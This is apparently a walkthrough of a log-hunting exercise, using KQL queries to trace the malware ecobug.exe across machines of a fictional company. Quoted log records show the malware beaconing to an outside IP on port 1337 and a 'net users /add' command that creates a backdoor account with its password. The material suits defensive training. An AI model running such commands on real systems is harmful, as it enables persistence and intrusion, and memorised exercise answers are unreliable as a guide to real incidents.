# How many records do we have of this file being created on Solvi Systems computers?

FileCreationEvents
| where filename contains "ecobug.exe"
| count // 39

# Let's go back and look at the process events on Carla's machine to see what happens after ecobug.exe is created.

# What IP address does ecobug.exe connect to in order to establish persistence?

let carlaUsername = Employees
| where name contains "carla wharton"
| distinct username;
ProcessEvents
| where username in (carlaUsername)
| where timestamp between (
datetime(2024-05-01 15:57:41) ..
datetime(2024-05-02 00:00:00)
)

{
"timestamp": "2024-05-01 17:38:25+00:00",
"parent_process_name": "cmd.exe",
"parent_process_hash": "614ca7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f",
"process_commandline": "ecobug.exe --timeout 6000 --dest 98.117.26.236 --port 1337",
"process_name": "cmd.exe",
"process_hash": "3ab93ac9ccbf195212e3791212a583cf71cb17813a4db8d16ae0739ef83c3d07",
"hostname": "JUSP-LAPTOP",
"username": "cawharton"
}

![alt text](image.png)

// 98.117.26.236

# What is the port number that is used?

// 1337

# We can now examine the NetworkFlow data to observe the persistent connection.

# How many times does Carla's machine connect to the suspicious IP address?

let carlaIP = Employees
| where name contains "carla wharton"
| distinct ip_addr;
NetworkFlow
| where dest_ip contains "98.117.26.236"
| where src_ip in (carlaIP)
| count //24

![alt text](image-1.png)

# How many times a day does Carla's machine make its recurring connection to the suspicious IP?

// 1

# At what time does this connection take place? (format hh:mm:ss)

It makes daily request at this time:

// 17:38:25

# How many total connections do we see between this IP and Solvi Systems employee machines?

NetworkFlow
| where dest_ip contains "98.117.26.236"
| count //470

# How many distinct employee machines are involved in those connections?

NetworkFlow
| where dest_ip contains "98.117.26.236"
| distinct src_ip
| count // 38

# We've gained some pretty good information on how the malware communicated with the threat actor's infrastructure. Let's go back to the malware to see what actions it performed on the victims' machines.

# A day after the malware is first executed the threat actor attempts to create a new user and add that user to the local administrators group.

# What is the name of the newly created user?

ProcessEvents
| where timestamp between (
datetime(2024-05-01 15:57:41) ..
datetime(2024-05-03 00:00:00)
)
| where process_commandline contains "net user" // gu@rd!an

{
"timestamp": "2024-05-02 16:28:22+00:00",
"parent_process_name": "cmd.exe",
"parent_process_hash": "614ca7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f",
"process_commandline": "net users /add gu@rd!an abc1toothree",
"process_name": "net.exe",
"process_hash": "53b7856f36182818af746616da608eaf4571bf48e00c9fb2293e2b745f22c63d",
"hostname": "BHMF-LAPTOP",
"username": "caocampo"
}

![alt text](image-2.png)

# What is that user's password?

// abc1toothree

# After the malware was executed on Carla's machine, a series of commands were run relating to reconnaissance on the compromised system.

# We can find these discovery commands.

# What was the last discovery command that the adversaries ran?

let carlaUsername = Employees
| where name contains "carla wharton"
| distinct username;
ProcessEvents
| where username in (carlaUsername)
| where timestamp between (
datetime(2024-05-01 15:57:41) ..
datetime(2024-05-03 00:00:00)
)
| where process_commandline contains "net" // net use

![alt text](image-3.png)
